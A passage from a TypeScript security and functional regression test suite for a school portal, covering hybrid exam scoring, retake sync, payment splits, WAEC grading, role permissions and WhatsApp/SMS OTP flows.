    assert.equal(plain.includes("Word of Faith"), true);
    assert.equal(plain.includes("Fee cleared & verified."), true);

    assert.equal(
      extractDomainFromEmailAddress("Word of Faith <noreply@wordoffaith.edu.ng>"),
      "wordoffaith.edu.ng"
    );

    const checks = evaluateProductionEnvReadiness({
      NEXTAUTH_URL: "https://portal.wordoffaith.edu.ng",
      EXAM_VAULT_SECRET: "a1b2c3d4e5f6g7h8i9j0k1l2m3n4o5p6",
      CRON_SECRET: "cronsecret123456",
      KV_REST_API_URL: "https://wofs.upstash.io",
      KV_REST_API_TOKEN: "tok",
      RESEND_API_KEY: "re_123",
      RESEND_FROM: "Portal <noreply@wordoffaith.edu.ng>",
      PAYSTACK_SECRET_KEY: "sk_live_secret_12345",
      NEXT_PUBLIC_PAYSTACK_PUBLIC_KEY: "pk_test_mismatch",
    });

    assert.equal(checks.find((c) => c.id === "upstash_rest")?.severity, "PASS");
    assert.equal(checks.find((c) => c.id === "email_transport")?.severity, "PASS");
    assert.equal(checks.find((c) => c.id === "paystack_secret")?.severity, "PASS");
    assert.equal(checks.find((c) => c.id === "paystack_mode_mismatch")?.severity, "FAIL");
    passed++;
  }

  // =========================================================================
  // SUITE 31: Hybrid Scoring Engine — Tenths Math & Backward Compatibility
  // =========================================================================
  {
    // Allocation validation (must sum to 600 tenths = 60 marks)
    assert.equal(validateHybridAllocationTenths(400, 200).valid, true);
    assert.equal(validateHybridAllocationTenths(300, 300).valid, true);
    assert.equal(validateHybridAllocationTenths(400, 300).valid, false);
    assert.equal(validateHybridAllocationTenths(0, 600).valid, false);

    // 34/40 + 17/20 = 51/60
    const r1 = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 340,
      theoryTenths: 170,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(r1.valid, true);
    assert.equal(r1.examScoreTenths, 510);
    assert.equal(r1.examResultStatus, "COMPLETED");

    // 30/30 + 30/30 = 60/60
    const r2 = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 300,
      theoryTenths: 300,
      cbtMaxTenths: 300,
      theoryMaxTenths: 300,
    });
    assert.equal(r2.valid, true);
    assert.equal(r2.examScoreTenths, 600);

    // 34.5/40 + 17.5/20 = 52/60
    const r3 = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: toScoreTenths(34.5),
      theoryTenths: toScoreTenths(17.5),
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(r3.valid, true);
    assert.equal(r3.examScoreTenths, 520);

    // Legacy COMBINED mode unchanged
    const legacy = computeHybridExamOutcome({
      examMode: "COMBINED",
      combinedExamTenths: 480,
    });
    assert.equal(legacy.valid, true);
    assert.equal(legacy.examScoreTenths, 480);
    assert.equal(legacy.examCbtTenths, null);
    assert.equal(legacy.examTheoryTenths, null);
    assert.equal(legacy.examResultStatus, "COMPLETED");
    passed++;
  }

  // =========================================================================
  // SUITE 32: Missing (NULL) vs Genuine Zero (0) & Completion States
  // =========================================================================
  {
    assert.equal(toScoreTenths(""), null, "Empty string must parse as null (missing)");
    assert.equal(toScoreTenths(null), null);
    assert.equal(toScoreTenths(0), 0, "Genuine 0 must remain 0 tenths");
    assert.equal(toScoreTenths("0"), 0);

    // CBT entered, Theory missing -> PARTIALLY_MARKED, examScoreTenths = null
    const partialCbt = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 340,
      theoryTenths: null,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(partialCbt.examResultStatus, "PARTIALLY_MARKED");
    assert.equal(partialCbt.examScoreTenths, null);
    assert.equal(partialCbt.provisionalExamTenths, 340);

    // Theory entered, CBT missing -> PARTIALLY_MARKED
    const partialTheory = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: null,
      theoryTenths: 150,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(partialTheory.examResultStatus, "PARTIALLY_MARKED");
    assert.equal(partialTheory.examScoreTenths, null);

    // Both missing -> PENDING
    const pendingBoth = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: null,
      theoryTenths: null,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(pendingBoth.examResultStatus, "PENDING");
    assert.equal(pendingBoth.examScoreTenths, null);

    // Genuine 0 Theory + 34 CBT -> COMPLETED (34/60)
    const zeroTheory = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 340,
      theoryTenths: 0,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(zeroTheory.examResultStatus, "COMPLETED");
    assert.equal(zeroTheory.examScoreTenths, 340);

    // Genuine 0 CBT + 0 Theory -> COMPLETED (0/60)
    const zeroBoth = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 0,
      theoryTenths: 0,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(zeroBoth.examResultStatus, "COMPLETED");
    assert.equal(zeroBoth.examScoreTenths, 0);
    passed++;
  }

  // =========================================================================
  // SUITE 33: Mandatory Retake Safety Test & Idempotent Component Sync
  // =========================================================================
  {
    // Initial state: CA = 30, CBT Objective = 32/40 (320), Theory = 18/20 (180), Exam Total = 50/60 (500)
    const initialTotalTenths = 300 + 500; // 80.0%
    assert.equal(gradeFor(initialTotalTenths).grade, "A1");

    // Student takes CBT retake: new official CBT = 87.5% -> 35/40 (350 tenths)
    const retakePlan = planStrictExamGradebookSync({
      targetColumn: "exam",
      syncTarget: "EXAM_CBT_COMPONENT",
      maxWeight: 40,
      examCbtMaxTenths: 400,
      examTheoryMaxTenths: 200,
      candidates: [
        {
          studentId: 77,
          attemptId: "att_retake_02",
          scoreTenths: 875, // 87.5% of 40 = 35.0 (350 tenths)
          existingCaScore: 30,
          existingExamScore: 50,
          existingExamCbtTenths: 320,
          existingExamTheoryTenths: 180,
          existingLastSyncAttemptId: "att_initial_01",
          existingStatus: "ENTERED",
        },
      ],
    });

    assert.equal(retakePlan.updatedCount, 1);
    const row = retakePlan.rows[0];
    assert.equal(row.willUpdate, true);
    assert.equal(row.nextExamCbtTenths, 350, "CBT must update to 35/40 (350 tenths)");
    assert.equal(row.preservedTheoryTenths, 180, "Saved Theory (18/20) MUST remain untouched");
    assert.equal(row.resultingHybridTotalTenths, 530, "Exam total must recalculate to 53/60");
    assert.equal(row.nextExamScore, 53);
    assert.equal(row.nextCaScore, 30, "CA score must remain untouched");

    // Verify server recomputation & grade parity (30 + 53 = 83.0%)
    const recomputed = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: row.nextExamCbtTenths,
      theoryTenths: row.preservedTheoryTenths,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(recomputed.examScoreTenths, 530);
    assert.equal(gradeFor(300 + (recomputed.examScoreTenths ?? 0)).grade, "A1");

    // Repeated import of identical attempt must be idempotent (UNCHANGED)
    const duplicateImport = planStrictExamGradebookSync({
      targetColumn: "exam",
      syncTarget: "EXAM_CBT_COMPONENT",
      maxWeight: 40,
      examCbtMaxTenths: 400,
      examTheoryMaxTenths: 200,
      candidates: [
        {
          studentId: 77,
          attemptId: "att_retake_02",
          scoreTenths: 875,
          existingCaScore: 30,
          existingExamScore: 53,
          existingExamCbtTenths: 350,
          existingExamTheoryTenths: 180,
          existingLastSyncAttemptId: "att_retake_02",
          existingStatus: "ENTERED",
        },
      ],
    });
    assert.equal(duplicateImport.updatedCount, 0);
    assert.equal(duplicateImport.unchangedCount, 1);
    assert.equal(duplicateImport.rows[0].skipReason, "UNCHANGED");
    passed++;
  }

  // =========================================================================
  // SUITE 34: Invalid Over-Max Rejection & Report Card / Broadsheet Formatting
  // =========================================================================
  {
    const overCbt = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 420, // 42/40 invalid!
      theoryTenths: 120,
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(overCbt.valid, false);

    const overTheory = computeHybridExamOutcome({
      examMode: "HYBRID",
      cbtTenths: 340,
      theoryTenths: 250, // 25/20 invalid!
      cbtMaxTenths: 400,
      theoryMaxTenths: 200,
    });
    assert.equal(overTheory.valid, false);

    const fmtComplete = formatExamScoreForReport(
      {
        ExamScore: 51,
        ExamScoreTenths: 510,
        ExamCbtTenths: 340,
        ExamTheoryTenths: 170,
        ExamCbtMaxTenths: 400,
        ExamTheoryMaxTenths: 200,
        ExamResultStatus: "COMPLETED",
      },
      true
    );
    assert.equal(fmtComplete.primaryText, "51");
    assert.equal(fmtComplete.breakdownText, "(CBT: 34 + Theory: 17)");
    assert.equal(fmtComplete.isIncomplete, false);

    const fmtPending = formatExamScoreForReport(
      {
        ExamScore: 0,
        ExamScoreTenths: null,
        ExamCbtTenths: 340,
        ExamTheoryTenths: null,
        ExamCbtMaxTenths: 400,
        ExamTheoryMaxTenths: 200,
        ExamResultStatus: "PARTIALLY_MARKED",
      },
      true
    );
    assert.equal(fmtPending.primaryText, "Pending");
    assert.equal(fmtPending.isIncomplete, true);
    passed++;
  }

  // =========================================================================
  // SUITE 35: Simulated Concurrent Theory Save + CBT Retake Sync Isolation
  // =========================================================================
  {
    // Simulate serialized row-locked DB state (mirrors PostgreSQL SELECT ... FOR UPDATE)
    const dbRow = {
      caTenths: 250,
      cbtTenths: 320 as number | null,
      theoryTenths: null as number | null,
      examTenths: null as number | null,
      status: "PARTIALLY_MARKED",
    };

    let lockChain = Promise.resolve();
    const withRowLock = <T>(fn: () => T): Promise<T> => {
      const next = lockChain.then(fn);
      lockChain = next.then(
        () => undefined,
        () => undefined
      );
      return next;
    };

    const teacherTheorySave = withRowLock(() => {
      // Teacher updates ONLY Paper 2 Theory = 18/20 (180), preserving DB CBT
      const out = computeHybridExamOutcome({
        examMode: "HYBRID",
        cbtTenths: dbRow.cbtTenths,
        theoryTenths: 180,
        cbtMaxTenths: 400,
        theoryMaxTenths: 200,
      });
      assert.equal(out.valid, true);
      dbRow.theoryTenths = out.examTheoryTenths;
      dbRow.examTenths = out.examScoreTenths;
      dbRow.status = out.examResultStatus;
    });

    const examOfficerRetakeSync = withRowLock(() => {
      // Exam Officer simultaneously syncs retake CBT = 35/40 (350), preserving DB Theory
      const out = computeHybridExamOutcome({
        examMode: "HYBRID",
        cbtTenths: 350,
        theoryTenths: dbRow.theoryTenths,
        cbtMaxTenths: 400,
        theoryMaxTenths: 200,
      });
      assert.equal(out.valid, true);
      dbRow.cbtTenths = out.examCbtTenths;
      dbRow.examTenths = out.examScoreTenths;
      dbRow.status = out.examResultStatus;
    });

    await Promise.all([teacherTheorySave, examOfficerRetakeSync]);

    assert.equal(dbRow.cbtTenths, 350, "Concurrent CBT retake must persist");
    assert.equal(dbRow.theoryTenths, 180, "Concurrent Theory mark must persist");
    assert.equal(dbRow.examTenths, 530, "Combined Exam total must be 53/60");
    assert.equal(dbRow.status, "COMPLETED");
    passed++;
  }

  // =========================================================================
  // SUITE 36: Database Partial Unique Index Governance Contract
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const seedScript = fs.readFileSync(
      path.join(rootDir, "scripts", "apply_v3_sql_and_seed.js"),
      "utf8"
    );
    const migrationSql = fs.readFileSync(
      path.join(
        rootDir,
        "prisma",
        "migrations",
        "20261128_official_exam_attempt_index",
        "migration.sql"
      ),
      "utf8"
    );
    const prismaSchema = fs.readFileSync(
      path.join(rootDir, "prisma", "schema.prisma"),
      "utf8"
    );

    assert.match(seedScript, /CREATE UNIQUE INDEX IF NOT EXISTS one_active_attempt/);
    assert.match(seedScript, /CREATE UNIQUE INDEX IF NOT EXISTS one_official_exam_attempt/);
    assert.match(migrationSql, /CREATE UNIQUE INDEX IF NOT EXISTS "one_active_attempt"/);
    assert.match(migrationSql, /CREATE UNIQUE INDEX IF NOT EXISTS "one_official_exam_attempt"/);
    assert.match(migrationSql, /"isRetakeCleared"\s*=\s*false/i);
    assert.match(prismaSchema, /one_official_exam_attempt/);
    passed++;
  }

  // =========================================================================
  // SUITE 37: Transactional Outbox Idempotency & Exponential Backoff (Phase 1.2)
  // =========================================================================
  {
    const seen = new Map<string, any>();
    const fakeTx = {
      integrationEvent: {
        upsert: async (args: any) => {
          const key = args.where.idempotencyKey;
          if (seen.has(key)) return seen.get(key);
          const created = { id: `evt_${seen.size + 1}`, ...args.create };
          seen.set(key, created);
          return created;
        },
      },
    };
    const e1 = await recordIntegrationEvent(fakeTx, {
      eventType: "PAYMENT_APPROVED",
      aggregateType: "Payment_Record",
      aggregateId: "44",
      idempotencyKey: "PAYMENT_APPROVED:44",
      payloadJson: { amount: 65000 },
      processImmediatelyAsProcessed: true,
    });
    const e2 = await recordIntegrationEvent(fakeTx, {
      eventType: "PAYMENT_APPROVED",
      aggregateType: "Payment_Record",
      aggregateId: "44",
      idempotencyKey: "PAYMENT_APPROVED:44",
      payloadJson: { amount: 65000 },
      processImmediatelyAsProcessed: true,
    });
    assert.equal(e1?.id, e2?.id, "Duplicate idempotencyKey must resolve to original outbox event");
    const t0 = new Date("2026-11-30T10:00:00Z");
    const b1 = computeOutboxNextRetryAt(1, t0);
    const b2 = computeOutboxNextRetryAt(2, t0);
    const b5 = computeOutboxNextRetryAt(10, t0);
    assert.equal(b1.getTime() - t0.getTime(), OUTBOX_BACKOFF_MS[0]);
    assert.equal(b2.getTime() - t0.getTime(), OUTBOX_BACKOFF_MS[1]);
    assert.equal(b5.getTime() - t0.getTime(), OUTBOX_BACKOFF_MS[OUTBOX_BACKOFF_MS.length - 1]);
    passed++;
  }

  // =========================================================================
  // SUITE 38: Notification Deduplication & Retry Backoff (Phase 1.3)
  // =========================================================================
  {
    const norm = normalizeUniqueEmailRecipients([
      " Bursar@WOFS.edu.ng ",
      "bursar@wofs.edu.ng",
      "not-an-email",
      null,
      undefined,
    ]);
    assert.deepEqual(norm, ["bursar@wofs.edu.ng"]);
    const k1 = buildNotificationDedupeKey({
      templateKey: "FEE_TELLER_SUBMITTED_BURSAR",
      recipient: "BURSAR@WOFS.EDU.NG",
      scopeKey: "PAY_99_BURSAR",
    });
    const k2 = buildNotificationDedupeKey({
      templateKey: "FEE_TELLER_SUBMITTED_BURSAR",
      recipient: "bursar@wofs.edu.ng",
      scopeKey: "PAY_99_BURSAR",
    });
    assert.equal(k1, k2);
    assert.equal(k1.length, 64);
    const base = new Date("2026-11-30T10:00:00Z");
    assert.ok(computeNotificationNextRetryAt(2, base).getTime() > computeNotificationNextRetryAt(1, base).getTime());
    passed++;
  }

  // =========================================================================
  // SUITE 39: Single-Use StaffInvite Governance Contract (Phase 2.2)
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const prismaSchema = fs.readFileSync(path.join(rootDir, "prisma", "schema.prisma"), "utf8");
    const adminActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "admin.ts"), "utf8");
    const proxyCode = fs.readFileSync(path.join(rootDir, "src", "proxy.ts"), "utf8");

    assert.match(prismaSchema, /revokedAt\s+DateTime\?/);
    assert.match(prismaSchema, /@@index\(\[email, usedAt\]\)/);
    assert.match(adminActions, /issueStaffInvitation/);
    assert.match(adminActions, /acceptStaffInvitation/);
    assert.match(adminActions, /revokeStaffInvitation/);
    assert.match(proxyCode, /\/portal\/staff-invite/);
    passed++;
  }

  // =========================================================================
  // SUITE 40: Student EnrolmentStatus & Fail-Closed CBT Gate (Phase 2.3 & 4.2)
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const regActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "studentRegistration.ts"), "utf8");
    const cbtActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "cbt.ts"), "utf8");
    const cbtExamsActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "cbtExams.ts"), "utf8");

    assert.match(regActions, /EXAM_ELIGIBILITY_CHANGED/);
    assert.match(regActions, /SUSPENDED/);
    assert.match(cbtActions, /EnrolmentStatus\s*!==\s*"ACTIVE"/);
    assert.doesNotMatch(
      cbtExamsActions,
      /\?\s*await checkStudentTermFeeClearance\([\s\S]*?\)\s*:\s*student\.HasPaidFees/
    );
    passed++;
  }

  // =========================================================================
  // SUITE 41: Payer Attribution, 80:20 Split & Step-Up Finance Gate (Phase 3)
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const paymentsCode = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "payments.ts"), "utf8");
    const feesUiCode = fs.readFileSync(path.join(rootDir, "src", "app", "portal", "(authenticated)", "fees", "page.tsx"), "utf8");
    const adminPayUiCode = fs.readFileSync(path.join(rootDir, "src", "app", "portal", "admin", "payments", "PaymentsClient.tsx"), "utf8");

    assert.match(paymentsCode, /payerName/);
    assert.match(paymentsCode, /payerRelationship/);
    assert.match(paymentsCode, /paymentPurpose/);
    assert.match(paymentsCode, /FEE_TRANSACTION_SUBMITTED/);
    assert.match(paymentsCode, /requireStepUpIfTotpEnabled\(actor\.UserID,\s*"approve payment record"\)/);
    assert.match(feesUiCode, /Paid By/);
    assert.match(adminPayUiCode, /Step-Up Verification/);

    const split = allocateTermPaymentKobo({
      grossPrincipalPaidKobo: BigInt(100_000),
      targetPortalFeeKobo: BigInt(100_000),
      alreadyAllocatedProviderKobo: BigInt(0),
      alreadyAllocatedSchoolPortalKobo: BigInt(0),
      gatewayFeeKobo: BigInt(0),
    });
    assert.equal(split.providerShareKobo, BigInt(80_000));
    assert.equal(split.schoolPortalShareKobo, BigInt(20_000));
    passed++;
  }

  // =========================================================================
  // SUITE 42: Central WAEC Grading & Immutable ReportCard Snapshot (Phase 5)
  // =========================================================================
  {
    assert.ok(WAEC_GRADE_SCALE_TABLE.length >= 8);
    assert.match(WAEC_GRADING_LEGEND_TEXT, /A1/);
    assert.equal(resolveGradeBandsForLevel("Primary 4")[0]?.remark, "Distinction");
    assert.equal(resolveGradeBandsForLevel("SSS 2")[0]?.remark, "Excellent");
    assert.equal(remarkForGrade("C5", null, "JSS 1"), "Credit");
    assert.equal(calculateGradeFromTenths(749, resolveGradeBandsForLevel("SSS 1")).grade, "B2");
    assert.equal(calculateGradeFromTenths(750, resolveGradeBandsForLevel("SSS 1")).grade, "A1");

    const rootDir = path.resolve(__dirname, "../../../..");
    const scratchCode = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "scratchCards.ts"), "utf8");
    const resultsUi = fs.readFileSync(path.join(rootDir, "src", "app", "portal", "(authenticated)", "results", "page.tsx"), "utf8");
    assert.match(scratchCode, /snapshotIntegrityValid/);
    assert.match(scratchCode, /subjectRows/);
    assert.match(resultsUi, /WAEC_GRADING_LEGEND_TEXT/);
    assert.match(resultsUi, /page-break-inside:\s*avoid/);
    passed++;
  }

  // =========================================================================
  // SUITE 43: Centralized RBAC Matrix & Step-Up Result/Term Gates (Phase 6)
  // =========================================================================
  {
    assert.ok(ROLE_PERMISSION_MATRIX.SUPER_ADMIN.capabilities.includes("MANAGE_SYSTEM"));
    assert.ok(!ROLE_PERMISSION_MATRIX.STUDENT.capabilities.includes("APPROVE_PAYMENTS"));
    assert.equal(ROLE_PERMISSION_MATRIX.FORM_MASTER.label, "Class Teacher");

    const rootDir = path.resolve(__dirname, "../../../..");
    const resultsActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "results.ts"), "utf8");
    const termsActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "terms.ts"), "utf8");
    const scratchActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "scratchCards.ts"), "utf8");

    assert.match(resultsActions, /requireStepUpIfTotpEnabled\(actor\.UserID,\s*"publish class broadsheet and report cards"\)/);
    assert.match(resultsActions, /requireStepUpIfTotpEnabled\(actor\.UserID,\s*"correct student gradebook score"\)/);
    assert.match(termsActions, /requireStepUpIfTotpEnabled/);
    assert.match(scratchActions, /create batch of scratch cards/);
    passed++;
  }

  // =========================================================================
  // SUITE 44: Health Console, Cron Drain & Ecosystem Migration Parity (Phase 7-8)
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const cronCode = fs.readFileSync(path.join(rootDir, "src", "app", "api", "cron", "cbt-reaper", "route.ts"), "utf8");
    const healthCode = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "systemHealth.ts"), "utf8");
    const migrationSql = fs.readFileSync(
      path.join(rootDir, "prisma", "migrations", "20261130_ecosystem_integration_foundation", "migration.sql"),
      "utf8"
    );

    assert.match(cronCode, /processPendingIntegrationEvents/);
    assert.match(cronCode, /retryFailedNotifications/);
    assert.match(healthCode, /getIntegrationHealthReport/);
    assert.match(migrationSql, /CREATE TABLE IF NOT EXISTS "IntegrationEvent"/);
    assert.match(migrationSql, /CREATE TABLE IF NOT EXISTS "NotificationDelivery"/);
    assert.match(migrationSql, /CREATE TABLE IF NOT EXISTS "SystemJobRun"/);
    assert.match(migrationSql, /ON DELETE RESTRICT ON UPDATE CASCADE/);
    passed++;
  }

  // =========================================================================
  // SUITE 45: Phone Normalization, OTP Message Builder & Multi-Channel Dedupe
  // =========================================================================
  {
    assert.equal(normalizeMessagingPhone("0803 123 4567"), "2348031234567");
    assert.equal(normalizeMessagingPhone("+2348031234567"), "2348031234567");
    assert.equal(normalizeMessagingPhone("8031234567"), "2348031234567");
    assert.equal(normalizeMessagingPhone("08000000000"), "", "Placeholder phone must fail closed");
    assert.equal(normalizeMessagingPhone("12345"), "", "Too-short phone must fail closed");

    const candidates = buildPhoneLookupCandidates("08031234567");
    assert.ok(candidates.includes("2348031234567"));
    assert.ok(candidates.includes("+2348031234567"));
    assert.ok(candidates.includes("08031234567"));

    assert.equal(looksLikePhoneIdentifier("08031234567"), true);
    assert.equal(looksLikePhoneIdentifier("WOFS-STU-2026-000001"), false);
    assert.equal(looksLikePhoneIdentifier("parent@wofs.edu.ng"), false);
    assert.match(maskMessagingPhone("08031234567") || "", /^\+234 803 \*\*\*\* 567$/);

    const uniquePhones = normalizeUniquePhoneRecipients([
      "08031234567",
      "+2348031234567",
      "08000000000",
      "09051112222",
    ]);
    assert.deepEqual(uniquePhones, ["2348031234567", "2349051112222"]);

    const waMsg = buildOtpSmsAndWhatsAppMessage({
      purpose: "PASSWORD_RESET",
      otpCode: "847291",
    });
    assert.match(waMsg, /847291/);
    assert.match(waMsg, /15 minutes/i);
    passed++;
  }

  // =========================================================================
  // SUITE 46: WhatsApp & SMS OTP Auth Flow & Schema Parity
  // =========================================================================
  {
    const rootDir = path.resolve(__dirname, "../../../..");
    const authActions = fs.readFileSync(path.join(rootDir, "src", "app", "actions", "auth.ts"), "utf8");
    const notificationsLib = fs.readFileSync(path.join(rootDir, "src", "lib", "notifications.ts"), "utf8");
    const prismaSchema = fs.readFileSync(path.join(rootDir, "prisma", "schema.prisma"), "utf8");
    const migrationSql = fs.readFileSync(
      path.join(rootDir, "prisma", "migrations", "20261202_whatsapp_sms_otp_auth", "migration.sql"),
      "utf8"
    );
    const registerPage = fs.readFileSync(path.join(rootDir, "src", "app", "portal", "register", "page.tsx"), "utf8");
    const forgotPage = fs.readFileSync(path.join(rootDir, "src", "app", "portal", "forgot-password", "page.tsx"), "utf8");

    assert.match(authActions, /dispatchOtpViaWhatsAppOrSms/);
    assert.doesNotMatch(authActions, /from\s+"@\/lib\/email";\s*[\s\S]*\bsendEmail\b/);
    assert.match(notificationsLib, /\[REDACTED_OTP_MESSAGE\]/);
    assert.match(notificationsLib, /channel === "WHATSAPP"/);
    assert.match(notificationsLib, /channel === "SMS"/);
    assert.match(prismaSchema, /@@index\(\[phone, type\]\)/);
    assert.match(prismaSchema, /@@index\(\[Phone\]\)/);
    assert.match(migrationSql, /ADD COLUMN IF NOT EXISTS "Phone"/);
    assert.match(registerPage, /otpChannel/);
    assert.match(forgotPage, /WhatsApp First \(Auto SMS Failover\)/);
    passed++;
  }

  console.log(`✅ ALL ${passed}/46 SECURITY & FUNCTIONAL REGRESSION TEST SUITES PASSED.`);
}

runSecurityRegressionSuite().catch((err) => {
  console.error("❌ Security regression suite failed:", err);
  process.exit(1);
});
